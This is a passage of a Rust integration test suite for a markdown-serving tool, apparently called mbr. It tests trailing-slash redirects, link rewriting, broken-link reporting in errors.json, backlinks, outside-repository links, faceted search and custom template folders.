            .headers()
            .get("location")
            .and_then(|v| v.to_str().ok()),
        Some("/docs/guide/?a=1&b=two")
    );
}

/// Static files are addressed by their exact name and must never gain a
/// trailing slash; directory listings and `/.mbr/*` keep their behaviour too.
#[tokio::test]
async fn test_canonical_redirect_leaves_non_markdown_alone() {
    let repo = TestRepo::new();
    repo.create_markdown("docs/guide.md", "# Guide");
    repo.create_static_file("images/photo.png", b"\x89PNG");
    repo.create_static_file("LICENSE", b"MIT");
    // A directory with no index file renders a listing.
    repo.create_dir("posts");
    repo.create_markdown("posts/one.md", "# One");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    for path in [
        "/images/photo.png",
        "/LICENSE",
        "/.mbr/theme.css",
        "/.mbr/site.json",
    ] {
        let response = server.get_no_redirect(path).await;
        assert_eq!(
            response.status(),
            200,
            "{path} must be served, not redirected"
        );
    }

    // A directory listing is not a markdown page; its handling is untouched.
    let listing = server.get_no_redirect("/posts/").await;
    assert_eq!(listing.status(), 200);
}

/// The end-to-end cascade the reported bug produced: land on the target page
/// via a slashless URL, and the sibling link on *that* page 404s. With the
/// redirect in place the browser is on the canonical URL before it ever reads
/// those links.
#[tokio::test]
async fn test_slashless_landing_does_not_break_the_next_hop() {
    let repo = TestRepo::new();
    repo.create_markdown("docs/guide.md", "# Guide\n\n[File](../folder/file)");
    repo.create_markdown("folder/file.md", "# File\n\n[Sibling](sibling.md)");
    repo.create_markdown("folder/sibling.md", "# Sibling");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    // 1. The extension-less link is emitted with the trailing slash.
    let guide = server.get_text("/docs/guide/").await;
    assert_html_contains(&guide, r#"href="../../folder/file/""#);

    // 2. Even so, a slashless URL reaching the server is redirected rather than
    //    served in place — the belt to that fix's braces.
    let redirect = server.get_no_redirect("/folder/file").await;
    assert_eq!(redirect.status(), 301);
    assert_eq!(
        redirect
            .headers()
            .get("location")
            .and_then(|v| v.to_str().ok()),
        Some("/folder/file/")
    );

    // 3. The target page's own sibling link resolves. `/folder/sibling/` is
    //    where `../sibling/` lands from `/folder/file/`; from `/folder/file` it
    //    would have landed on `/sibling/`, which 404s.
    let file = server.get_text("/folder/file/").await;
    assert_html_contains(&file, r#"href="../sibling/""#);
    assert_eq!(server.get("/folder/sibling/").await.status(), 200);
    assert_eq!(
        server.get("/sibling/").await.status(),
        404,
        "sanity: the URL a slashless landing would have produced really is a 404"
    );
}

// ==================== Extension-less Link Target Tests ====================

/// The reported bug at the layer that causes it. An extension-less markdown
/// target must gain the trailing slash its canonical URL has; an extension-less
/// *static* file must not, or every `LICENSE`/`Makefile` link in the repository
/// breaks instead.
#[tokio::test]
async fn test_extensionless_link_targets_are_distinguished() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "docs/guide.md",
        "# Guide\n\n[Page](../folder/file)\n\n[Page With Ext](../folder/file.md)\n\n\
         [License](../LICENSE)\n\n[Makefile](Makefile)",
    );
    repo.create_markdown("folder/file.md", "# File");
    repo.create_static_file("LICENSE", b"MIT");
    repo.create_static_file("docs/Makefile", b"all:");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;
    let html = server.get_text("/docs/guide/").await;

    assert_html_contains(&html, r#"href="../../folder/file/""#);
    assert_html_not_contains(&html, r#"href="../../folder/file""#);
    assert_html_contains(&html, r#"href="../../LICENSE""#);
    assert_html_contains(&html, r#"href="../Makefile""#);
    assert_html_not_contains(&html, r#"href="../../LICENSE/""#);
    assert_html_not_contains(&html, r#"href="../Makefile/""#);
}

/// The same distinction from an index page, where no `../` compensation
/// applies.
#[tokio::test]
async fn test_extensionless_link_targets_from_index_page() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "docs/index.md",
        "# Docs\n\n[Guide](guide)\n\n[Makefile](Makefile)",
    );
    repo.create_markdown("docs/guide.md", "# Guide");
    repo.create_static_file("docs/Makefile", b"all:");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;
    let html = server.get_text("/docs/").await;

    assert_html_contains(&html, r#"href="guide/""#);
    assert_html_contains(&html, r#"href="Makefile""#);
    assert_html_not_contains(&html, r#"href="Makefile/""#);
}

/// Every way an author spells a link to a page or a folder — relative or
/// root-relative, with or without `.md` or a trailing slash, a folder with an
/// index note or a plain listing — renders the canonical, slash-terminated
/// href, and none of them is reported in `errors.json`. The reported defect
/// was `[](../abc)` for `../abc.md`; the root-relative `[](/abc)` was emitted
/// slashless and flagged `broken_internal_link`.
#[tokio::test]
async fn test_every_page_link_spelling_renders_canonical_and_clean() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "notes/page.md",
        "# Page\n\n\
         [a](../abc) [b](../abc/) [c](../abc.md) [d](/abc) [e](/abc/) [f](/abc.md)\n\n\
         [g](../abc#part) [h](/abc?x=1#part)\n\n\
         [i](../withindex) [j](/withindex) [k](../noindex) [l](/noindex)\n\n\
         [m](../LICENSE) [n](/LICENSE)\n",
    );
    repo.create_markdown("abc.md", "# Abc\n\n## Part\n");
    repo.create_markdown("withindex/index.md", "# With Index");
    repo.create_markdown("noindex/one.md", "# One");
    repo.create_static_file("LICENSE", b"MIT");
    // Linked only by the root-relative spelling.
    repo.create_markdown("rooted.md", "# Rooted\n\n[abc](/abc)\n");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;
    let html = server.get_text("/notes/page/").await;

    for href in [
        r#"href="../../abc/""#,
        r#"href="/abc/""#,
        r#"href="../../abc/#part""#,
        r#"href="/abc/?x=1#part""#,
        r#"href="../../withindex/""#,
        r#"href="/withindex/""#,
        r#"href="../../noindex/""#,
        r#"href="/noindex/""#,
        r#"href="../../LICENSE""#,
        r#"href="/LICENSE""#,
    ] {
        assert_html_contains(&html, href);
    }
    for slashless in [
        r#"href="../../abc""#,
        r#"href="/abc""#,
        r#"href="/withindex""#,
        r#"href="../../noindex""#,
        r#"href="/LICENSE/""#,
    ] {
        assert_html_not_contains(&html, slashless);
    }

    let json: serde_json::Value = server
        .get("/notes/page/errors.json")
        .await
        .json()
        .await
        .unwrap();
    let errors = json["errors"].as_array().unwrap();
    assert!(
        errors.is_empty(),
        "every spelling is a working link: {errors:?}"
    );

    // links.json lists each target at its canonical URL.
    let links: serde_json::Value = server
        .get("/notes/page/links.json")
        .await
        .json()
        .await
        .unwrap();
    let outbound: Vec<&str> = links["outbound"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|l| l["to"].as_str())
        .collect();
    for target in ["/abc/", "/withindex/", "/noindex/"] {
        assert!(outbound.contains(&target), "{target} in {outbound:?}");
    }
    assert!(
        !outbound.iter().any(|t| *t == "/abc" || *t == "/abc.md"),
        "no non-canonical target: {outbound:?}"
    );

    // And the target shows both backlinks, the root-relative-only one
    // included. The backlink index is built in the background; poll for it.
    let mut sources: Vec<String> = Vec::new();
    for _ in 0..50 {
        let json: serde_json::Value = server.get("/abc/links.json").await.json().await.unwrap();
        sources = json["inbound"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|l| l["from"].as_str().map(str::to_string))
            .collect();
        if sources.iter().any(|s| s == "/rooted/") && sources.iter().any(|s| s == "/notes/page/") {
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    assert!(
        sources.iter().any(|s| s == "/rooted/") && sources.iter().any(|s| s == "/notes/page/"),
        "/abc/ must show backlinks from /rooted/ and /notes/page/: {sources:?}"
    );
}

// ==================== Page Error Reporting Tests ====================

/// `errors.json` must judge the href that actually went into the HTML. A link
/// re-derived from the markdown source re-applies the same rules the transform
/// used, so a transform defect is invisible to it by construction.
#[tokio::test]
async fn test_errors_json_reports_non_canonical_and_escaping_links() {
    let repo = TestRepo::new();
    // Raw HTML hrefs go through the link transform like markdown links (a
    // root-relative page link gains its trailing slash), but an *unquoted*
    // value is left as written, which is how a hand-authored non-canonical URL
    // or a `../` chain above the root still reaches the page (a quoted one is
    // an outside link, pointed at `/.mbr/outside/`), and is reported as
    // emitted.
    repo.create_markdown(
        "docs/guide.md",
        "# Guide\n\n<a href=/folder/file>no trailing slash</a>\n\n\
         <a href=../../../escape/target/>above root</a>\n\n\
         <a href=\"/folder/file/\">canonical</a>\n",
    );
    repo.create_markdown("folder/file.md", "# File");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let json: serde_json::Value = server
        .get("/docs/guide/errors.json")
        .await
        .json()
        .await
        .unwrap();
    let errors = json["errors"].as_array().unwrap();
    let targets: Vec<&str> = errors
        .iter()
        .filter(|e| e["type"] == "broken_internal_link")
        .filter_map(|e| e["target"].as_str())
        .collect();

    assert!(
        targets.contains(&"/folder/file"),
        "a page link with no trailing slash must be reported: {errors:?}"
    );
    assert!(
        targets.contains(&"../../../escape/target/"),
        "a link escaping the repository root must be reported: {errors:?}"
    );
    assert!(
        !targets.contains(&"/folder/file/"),
        "the canonical spelling must not be reported: {errors:?}"
    );
}

/// Links out of the repository — `~/…` and a `../` chain above the root — are
/// not broken links: they point at `/.mbr/outside/`, which serves, and
/// `errors.json` reports none of them. A target under a symlink mount becomes
/// the mount's in-vault page instead.
#[tokio::test]
async fn test_outside_links_point_at_the_viewer_and_are_not_reported() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "notes/projects.md",
        "# Projects\n\n[todo](~/src/ledgeline/TODO.md#next)\n\n\
         [above](../../elsewhere/x.md)\n\n\
         <a href=\"../../raw.md\">raw</a>\n",
    );

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let html = server.get_text("/notes/projects/").await;
    assert_html_contains(
        &html,
        "href=\"/.mbr/outside/?path=~/src/ledgeline/TODO.md\"",
    );
    // The local server names a `../` escape by the absolute path it resolves to.
    let parent = repo
        .path()
        .canonicalize()
        .unwrap()
        .parent()
        .unwrap()
        .to_path_buf();
    // Built and encoded the way the server does, so it holds on Windows too
    // (`C:\…\elsewhere\x.md`, percent-encoded, no `\\?\` prefix).
    let expected_above = format!(
        "href=\"{}\"",
        mbr::outside_link::viewer_url(&mbr::outside_link::display_path(
            &parent.join("elsewhere").join("x.md")
        ))
    );
    assert_html_not_contains(&html, r"%5C%5C%3F%5C");
    assert_html_contains(&html, &expected_above);
    assert_html_not_contains(&html, "../~/");

    let viewer = server.get_no_redirect("/.mbr/outside/?path=~/x.md").await;
    assert_eq!(viewer.status(), 200);
    let body = viewer.text().await.unwrap();
    assert_html_contains(&body, "<mbr-outside-link>");
    assert_html_not_contains(&body, "~/x.md");

    let json: serde_json::Value = server
        .get("/notes/projects/errors.json")
        .await
        .json()
        .await
        .unwrap();
    let broken: Vec<&serde_json::Value> = json["errors"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|e| e["type"] == "broken_internal_link")
        .collect();
    assert!(
        broken.is_empty(),
        "outside links are not broken: {broken:?}"
    );

    // links.json records them as external links to the viewer, never as
    // internal links to pages that do not exist.
    let links: serde_json::Value = server
        .get("/notes/projects/links.json")
        .await
        .json()
        .await
        .unwrap();
    let outbound = links["outbound"].as_array().unwrap();
    assert!(
        outbound.iter().all(|l| l["internal"] == false),
        "no outside link is internal: {outbound:?}"
    );
}

/// An outside link whose target lies under a symlink mount is the mount's
/// in-vault page, in the HTML and in `links.json`.
#[cfg(unix)]
#[tokio::test]
async fn test_outside_link_into_a_mount_becomes_the_in_vault_page() {
    let outside = tempfile::Builder::new()
        .prefix("mbr-outside-mount-")
        .tempdir()
        .unwrap();
    let project = outside.path().join("ledgeline");
    std::fs::create_dir_all(&project).unwrap();
    std::fs::write(project.join("TODO.md"), "# Todo\n").unwrap();

    let repo = TestRepo::new();
    std::os::unix::fs::symlink(&project, repo.path().join("ledgeline")).unwrap();
    let canonical = project.canonicalize().unwrap();
    // An absolute target is written relative to the root's parent, as a note
    // beside both folders would link it.
    let root_parent = repo
        .path()
        .canonicalize()
        .unwrap()
        .parent()
        .unwrap()
        .to_path_buf();
    let relative = pathdiff_like(&canonical.join("TODO.md"), &root_parent);
    repo.create_markdown(
        "projects.md",
        &format!("# Projects\n\n[todo](../{relative}#next)\n"),
    );

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let html = server.get_text("/projects/").await;
    assert_html_contains(&html, "href=\"/ledgeline/TODO/#next\"");
    assert_eq!(
        server.get_no_redirect("/ledgeline/TODO/").await.status(),
        200
    );

    let json: serde_json::Value = server
        .get("/projects/errors.json")
        .await
        .json()
        .await
        .unwrap();
    assert!(
        !json["errors"]
            .as_array()
            .unwrap()
            .iter()
            .any(|e| e["type"] == "broken_internal_link"),
        "{json}"
    );
    let links: serde_json::Value = server
        .get("/projects/links.json")
        .await
        .json()
        .await
        .unwrap();
    assert!(
        links["outbound"]
            .as_array()
            .unwrap()
            .iter()
            .any(|l| l["to"] == "/ledgeline/TODO/" && l["internal"] == true),
        "{links}"
    );
}

/// `path` relative to `base` when `base` is one of its ancestors.
#[cfg(unix)]
fn pathdiff_like(path: &std::path::Path, base: &std::path::Path) -> String {
    path.strip_prefix(base)
        .expect("base is an ancestor")
        .to_string_lossy()
        .into_owned()
}

/// The complement: a page whose links are all canonical reports nothing, so the
/// new checks cannot turn the error badge into permanent noise.
#[tokio::test]
async fn test_errors_json_stays_silent_for_canonical_links() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "docs/guide.md",
        "# Guide\n\n[Ext](../folder/file)\n\n[Dot Md](../folder/file.md)\n\n\
         [License](../LICENSE)\n\n[Sibling](other.md)\n",
    );
    repo.create_markdown("docs/other.md", "# Other");
    repo.create_markdown("folder/file.md", "# File");
    repo.create_static_file("LICENSE", b"MIT");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let json: serde_json::Value = server
        .get("/docs/guide/errors.json")
        .await
        .json()
        .await
        .unwrap();
    let errors = json["errors"].as_array().unwrap();
    assert!(
        !errors.iter().any(|e| e["type"] == "broken_internal_link"),
        "no link on this page is defective: {errors:?}"
    );
}

/// Regression: `NonCanonical` was applied to everything the resolver did not
/// call a static file, so a link to a directory listing, a tag page or a tag
/// source index without a trailing slash was reported `broken_internal_link` —
/// while the same URL served 200 in place, with no redirect.
///
/// The test asserts both halves, because "reported broken" is only a defect in
/// combination with "actually serves": each target is fetched without following
/// redirects and must answer 200 on the exact slashless URL that was flagged.
#[tokio::test]
async fn test_errors_json_ignores_slashless_directory_and_tag_links() {
    let repo = TestRepo::new();
    // Raw hrefs, so the link transform cannot quietly rewrite them; this is the
    // spelling a hand-authored nav or an absolute link produces.
    repo.create_markdown(
        "docs/guide.md",
        "# Guide\n\n<a href=\"/gallery\">directory</a>\n\n\
         <a href=\"/tags/rust\">tag page</a>\n\n\
         <a href=\"/tags\">tag index</a>\n",
    );
    // `gallery/` has no index file, so it resolves to a DirectoryListing.
    repo.create_markdown("gallery/one.md", "# One");
    repo.create_markdown("tagged.md", "---\ntags: [rust]\n---\n\n# Tagged");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    for path in ["/gallery", "/tags/rust", "/tags"] {
        assert_eq!(
            server.get_no_redirect(path).await.status(),
            200,
            "{path} must serve in place — not even a redirect repairs a spelling \
             that was never wrong, which is what makes flagging it a false positive"
        );
    }

    let json: serde_json::Value = server
        .get("/docs/guide/errors.json")
        .await
        .json()
        .await
        .unwrap();
    let errors = json["errors"].as_array().unwrap();
    let targets: Vec<&str> = errors
        .iter()
        .filter(|e| e["type"] == "broken_internal_link")
        .filter_map(|e| e["target"].as_str())
        .collect();

    assert!(
        targets.is_empty(),
        "directory, tag page and tag index links are canonical however they are \
         spelled, but these were reported: {targets:?}"
    );
}

/// Regression: a page whose body linked its media through the viewer endpoints
/// had every one of those links reported `broken_internal_link`, while each URL
/// served the viewer perfectly. `/.mbr/*` is answered by axum routes, not by
/// `resolve_request_path`, so the resolver's `NotFound` verdict on
/// `.mbr/videos` said nothing about whether the link works.
///
/// Asserts both halves — the URLs serve 200 *and* nothing is reported — because
/// "reported broken" is only a defect in combination with "actually serves".
#[tokio::test]
async fn test_errors_json_ignores_media_viewer_links() {
    let repo = TestRepo::new();
    repo.create_static_file("videos/demo.mp4", b"\x00\x00\x00\x18ftypmp42");
    repo.create_static_file("images/photo.jpg", b"\xff\xd8\xff\xe0");
    // Markdown syntax for the viewer links, because that is how a generated
    // media index is authored and it puts the link transform in the loop; a raw
    // href for the asset, the spelling hand-written navigation uses.
    repo.create_markdown(
        "docs/guide.md",
        "# Guide\n\n\
         [demo](/.mbr/videos/?path=%2Fvideos%2Fdemo.mp4)\n\n\
         [photo](/.mbr/images/?path=%2Fimages%2Fphoto.jpg)\n\n\
         <a href=\"/.mbr/site.json\">site index</a>\n",
    );

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    // The transform must leave these alone: an href it rewrote would be a
    // different bug wearing the same symptom.
    let html = server.get_text("/docs/guide/").await;
    assert_html_contains(&html, "href=\"/.mbr/videos/?path=%2Fvideos%2Fdemo.mp4\"");
    assert_html_contains(&html, "href=\"/.mbr/images/?path=%2Fimages%2Fphoto.jpg\"");

    for path in [
        "/.mbr/videos/?path=%2Fvideos%2Fdemo.mp4",
        "/.mbr/images/?path=%2Fimages%2Fphoto.jpg",
        "/.mbr/site.json",
    ] {
        assert_eq!(
            server.get_no_redirect(path).await.status(),
            200,
            "{path} must serve — flagging a working URL is the whole bug"
        );
    }

    let json: serde_json::Value = server
        .get("/docs/guide/errors.json")
        .await
        .json()
        .await
        .unwrap();
    let targets: Vec<&str> = json["errors"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|e| e["type"] == "broken_internal_link")
        .filter_map(|e| e["target"].as_str())
        .collect();

    assert!(
        targets.is_empty(),
        "`/.mbr/` is mbr's own namespace and is not the resolver's to judge, \
         but these were reported: {targets:?}"
    );
}

// ==================== Backlink Resolution Tests ====================

/// Regression for the double-compensated backlink target. `docs/beta.md` is
/// served at `/docs/beta/`; its `alpha.md` link is transformed to `../alpha/`,
/// and resolving *that* with the page's `is_index_file` strips the last URL
/// segment a second time, recording the backlink on `/alpha/`. The bug was
/// masked at the repository root, where the clamp on an above-root `..`
/// cancelled the extra hop — so this fixture is deliberately one folder deep.
#[tokio::test]
async fn test_backlinks_resolve_inside_a_subfolder() {
    let repo = TestRepo::new();
    repo.create_markdown("docs/alpha.md", "# Alpha");
    repo.create_markdown("docs/beta.md", "# Beta\n\n[Alpha](alpha.md)");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    // The backlink index is built in the background; poll briefly for it.
    let mut inbound = serde_json::Value::Null;
    for _ in 0..50 {
        let json: serde_json::Value = server
            .get("/docs/alpha/links.json")
            .await
            .json()
            .await
            .unwrap();
        inbound = json["inbound"].clone();
        if inbound.as_array().is_some_and(|a| !a.is_empty()) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }

    let sources: Vec<&str> = inbound
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|l| l["from"].as_str())
        .collect();
    assert!(
        sources.contains(&"/docs/beta/"),
        "docs/beta.md links to docs/alpha.md, so /docs/alpha/ must show that \
         backlink: {inbound:?}"
    );

    // `/alpha/` is where the bug filed the backlink, and it is not a page at
    // all — so the backlink was not merely misplaced, it was unreachable.
    assert_eq!(
        server.get("/alpha/").await.status(),
        404,
        "/alpha/ must not exist; that is what made the misfiled backlink invisible"
    );
}

// ==================== Faceted Search Tests ====================

#[tokio::test]
async fn test_search_with_facet() {
    let repo = TestRepo::new();
    let mut frontmatter = HashMap::new();
    frontmatter.insert("category", "programming");
    frontmatter.insert("title", "Rust Guide");
    repo.create_markdown_with_frontmatter("rust.md", &frontmatter, "Learn Rust programming.");

    let mut other_fm = HashMap::new();
    other_fm.insert("category", "cooking");
    other_fm.insert("title", "Recipe Book");
    repo.create_markdown_with_frontmatter("recipe.md", &other_fm, "Cooking recipes.");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    // Search with facet should only find matching file
    let response = server
        .post_json("/.mbr/search", r#"{"q": "category:programming"}"#)
        .await;
    assert_eq!(response.status(), 200);

    let body: serde_json::Value = response.json().await.unwrap();
    let results = body["results"].as_array().unwrap();

    // Should find rust.md but not recipe.md
    assert!(
        results
            .iter()
            .any(|r| r["url_path"].as_str().unwrap().contains("rust")),
        "Expected to find 'rust' in results: {:?}",
        results
    );
    assert!(
        !results
            .iter()
            .any(|r| r["url_path"].as_str().unwrap().contains("recipe")),
        "Should not find 'recipe' in results: {:?}",
        results
    );
}

/// `when:-30d` resolves against the request's `today`, not the server clock,
/// and a date-facet-only query reports the matched date.
#[tokio::test]
async fn test_search_date_facet_with_explicit_today() {
    let repo = TestRepo::new();
    repo.create_markdown("daily/2026-10-31.md", "# Saturday\n\nNotes.");
    let mut frontmatter = HashMap::new();
    frontmatter.insert("date", "2025-01-01");
    repo.create_markdown_with_frontmatter("old.md", &frontmatter, "Old note.");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    // Every fixture was written after 2026-11-05, so only the daily note's
    // filename date can fall in the 30 days up to it.
    let response = server
        .post_json(
            "/.mbr/search",
            r#"{"q": "when:-30d", "today": "2026-11-05"}"#,
        )
        .await;
    assert_eq!(response.status(), 200);
    let body: serde_json::Value = response.json().await.unwrap();
    let results = body["results"].as_array().unwrap();
    assert_eq!(results.len(), 1, "{results:?}");
    assert_eq!(results[0]["url_path"], "/daily/2026-10-31/");
    assert_eq!(
        results[0]["matched_date"],
        serde_json::json!({"date": "2026-10-31", "field": "date"})
    );

    // A month earlier: the same query matches nothing.
    let response = server
        .post_json(
            "/.mbr/search",
            r#"{"q": "when:-30d", "today": "2026-10-15", "filetype": "all"}"#,
        )
        .await;
    let body: serde_json::Value = response.json().await.unwrap();
    assert_eq!(body["results"], serde_json::json!([]), "{body}");
}

#[tokio::test]
async fn test_search_facet_contains_match() {
    let repo = TestRepo::new();
    let mut frontmatter = HashMap::new();
    frontmatter.insert("category", "systems programming");
    repo.create_markdown_with_frontmatter("systems.md", &frontmatter, "Low-level code.");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    // Facet should use contains match
    let response = server
        .post_json("/.mbr/search", r#"{"q": "category:programming"}"#)
        .await;
    assert_eq!(response.status(), 200);

    let body: serde_json::Value = response.json().await.unwrap();
    let results = body["results"].as_array().unwrap();

    assert!(
        !results.is_empty(),
        "Should find file with 'systems programming' category"
    );
}

#[tokio::test]
async fn test_search_facet_case_insensitive() {
    let repo = TestRepo::new();
    let mut frontmatter = HashMap::new();
    frontmatter.insert("language", "RUST");
    repo.create_markdown_with_frontmatter("code.md", &frontmatter, "Some code.");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    // Facet should be case-insensitive
    let response = server
        .post_json("/.mbr/search", r#"{"q": "language:rust"}"#)
        .await;
    assert_eq!(response.status(), 200);

    let body: serde_json::Value = response.json().await.unwrap();
    assert!(
        body["total_matches"].as_i64().unwrap() >= 1,
        "Should find file with case-insensitive facet match"
    );
}

#[tokio::test]
async fn test_search_with_folder_scope() {
    let repo = TestRepo::new();
    repo.create_dir("docs");
    repo.create_dir("blog");
    repo.create_markdown("docs/guide.md", "# Guide\n\nDocumentation guide.");
    repo.create_markdown("blog/post.md", "# Post\n\nBlog post about guides.");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    // Search everywhere
    let response = server
        .post_json(
            "/.mbr/search",
            r#"{"q": "guide", "folder_scope": "everywhere"}"#,
        )
        .await;
    let body: serde_json::Value = response.json().await.unwrap();
    let all_results = body["results"].as_array().unwrap().len();

    // Search in docs folder only
    let response = server
        .post_json(
            "/.mbr/search",
            r#"{"q": "guide", "folder": "/docs/", "folder_scope": "current"}"#,
        )
        .await;
    let body: serde_json::Value = response.json().await.unwrap();
    let docs_results = body["results"].as_array().unwrap();

    // Docs-only search should return fewer results
    assert!(
        docs_results.len() < all_results || all_results == 1,
        "Folder-scoped search should be more specific"
    );

    // Docs-only search should only contain /docs/ paths
    for r in docs_results {
        assert!(
            r["url_path"].as_str().unwrap().starts_with("/docs/"),
            "Result should be in /docs/: {}",
            r["url_path"]
        );
    }
}

#[tokio::test]
async fn test_search_arbitrary_frontmatter_field() {
    let repo = TestRepo::new();
    let mut frontmatter = HashMap::new();
    frontmatter.insert("author", "Alice Smith");
    frontmatter.insert("title", "An Article");
    repo.create_markdown_with_frontmatter("article.md", &frontmatter, "Content.");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    // Should be able to search custom frontmatter fields
    let response = server
        .post_json("/.mbr/search", r#"{"q": "author:alice"}"#)
        .await;
    assert_eq!(response.status(), 200);

    let body: serde_json::Value = response.json().await.unwrap();
    assert!(
        body["total_matches"].as_i64().unwrap() >= 1,
        "Should find file by custom frontmatter field 'author'"
    );
}

/// Result url_paths of a search, for membership assertions.
async fn search_paths(server: &TestServer, body: &str) -> Vec<String> {
    let response = server.post_json("/.mbr/search", body).await;
    assert_eq!(response.status(), 200);
    let body: serde_json::Value = response.json().await.unwrap();
    body["results"]
        .as_array()
        .unwrap()
        .iter()
        .map(|r| r["url_path"].as_str().unwrap().to_string())
        .collect()
}

/// Contacts: `company:acme` must find a person whose `company` is a wikilink,
/// through the generic facet path — no contact-specific search code.
#[tokio::test]
async fn test_search_company_facet_matches_wikilink_company() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "people/jane.md",
        "---\ntype: person\ntitle: Jane Doe\ncompany: \"[[Acme Corp]]\"\n---\nNotes.",
    );
    repo.create_markdown(
        "people/sam.md",
        "---\ntype: person\ntitle: Sam Lee\ncompany: Globex\n---\nNotes.",
    );

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let paths = search_paths(&server, r#"{"q": "company:acme"}"#).await;
    assert_eq!(paths, vec!["/people/jane/".to_string()]);
}

/// The search panel's note-type selector writes `type:"Meeting Notes"` for a
/// type containing spaces; the quoted value must reach the facet whole.
#[tokio::test]
async fn test_search_quoted_type_facet() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "standup.md",
        "---\ntype: Meeting Notes\ntitle: Standup\n---\nBody.",
    );
    repo.create_markdown("memo.md", "---\ntype: Meeting\ntitle: Memo\n---\nBody.");
    repo.create_markdown("other.md", "---\ntype: Notes\ntitle: Other\n---\nBody.");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let paths = search_paths(
        &server,
        r#"{"q": "type:\"Meeting Notes\"", "scope": "metadata"}"#,
    )
    .await;
    assert_eq!(paths, vec!["/standup/".to_string()]);
}

#[tokio::test]
async fn test_search_mixed_terms_and_facets() {
    let repo = TestRepo::new();
    let mut frontmatter = HashMap::new();
    frontmatter.insert("category", "tutorial");
    frontmatter.insert("title", "Rust Async Tutorial");
    repo.create_markdown_with_frontmatter("async.md", &frontmatter, "Learn async in Rust.");

    let mut other_fm = HashMap::new();
    other_fm.insert("category", "tutorial");
    other_fm.insert("title", "Python Basics");
    repo.create_markdown_with_frontmatter("python.md", &other_fm, "Learn Python basics.");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    // Search with both term and facet
    let response = server
        .post_json("/.mbr/search", r#"{"q": "rust category:tutorial"}"#)
        .await;
    let body: serde_json::Value = response.json().await.unwrap();
    let results = body["results"].as_array().unwrap();

    // Should find rust tutorial but not python tutorial
    assert!(
        results
            .iter()
            .any(|r| r["url_path"].as_str().unwrap().contains("async")),
        "Expected to find Rust tutorial: {:?}",
        results
    );
}

// ============================================================================
// Template Folder Tests
// ============================================================================

/// Helper to start a test server with template_folder option.
struct TestServerWithTemplates {
    port: u16,
    client: reqwest::Client,
    _handle: tokio::task::JoinHandle<()>,
}

impl TestServerWithTemplates {
    async fn start(repo: &TestRepo, template_folder: Option<std::path::PathBuf>) -> Self {
        let port = find_available_port();
        let root_dir = repo.path().to_path_buf();

        let handle = tokio::spawn(async move {
            let mut config = test_server_config(port, root_dir);
            config.template_folder = template_folder;
            let server = mbr::server::Server::init(config).expect("Failed to initialize server");

            server.start().await.expect("test server failed to start");
        });

        tokio::time::sleep(Duration::from_millis(100)).await;

        let client = mbr::http_client(Duration::from_secs(5));

        Self {
            port,
            client,
            _handle: handle,
        }
    }

    fn url(&self, path: &str) -> String {
        format!("http://127.0.0.1:{}{}", self.port, path)
    }

    async fn get(&self, path: &str) -> reqwest::Response {
        self.client
            .get(self.url(path))
            .send()
            .await
            .expect("Failed to make request")
    }

    async fn get_text(&self, path: &str) -> String {
        self.get(path)
            .await
            .text()
            .await
            .expect("Failed to get text")
    }
}

#[tokio::test]
async fn test_template_folder_serves_css() {
    let repo = TestRepo::new();

    // Create a custom template folder with a custom CSS file
    let template_dir = repo.path().join("custom-templates");
    std::fs::create_dir_all(&template_dir).unwrap();
    std::fs::write(
        template_dir.join("theme.css"),
        "/* Custom theme CSS */\nbody { color: red; }",
    )
    .unwrap();

    let server = TestServerWithTemplates::start(&repo, Some(template_dir)).await;
    let response = server.get("/.mbr/theme.css").await;

    assert_eq!(response.status(), 200);
    let body = response.text().await.unwrap();
    assert!(
        body.contains("Custom theme CSS"),
        "Should serve custom theme.css from template folder"
    );
}

#[tokio::test]
async fn test_template_folder_serves_js_from_js_subdir() {
    let repo = TestRepo::new();

    // Create a custom template folder with components-js/ subdirectory for components
    let template_dir = repo.path().join("custom-templates");
    std::fs::create_dir_all(template_dir.join("components-js")).unwrap();
    std::fs::write(
        template_dir.join("components-js/mbr-components.min.js"),
        "// Custom components JS",
    )
    .unwrap();

    let server = TestServerWithTemplates::start(&repo, Some(template_dir)).await;
    let response = server.get("/.mbr/components/mbr-components.min.js").await;

    assert_eq!(response.status(), 200);
    let body = response.text().await.unwrap();
    assert!(
        body.contains("Custom components JS"),
        "Should serve components from template_folder/components-js/"
    );
}

#[tokio::test]
async fn test_template_folder_falls_back_to_defaults() {
    let repo = TestRepo::new();

    // Create an empty template folder
    let template_dir = repo.path().join("custom-templates");
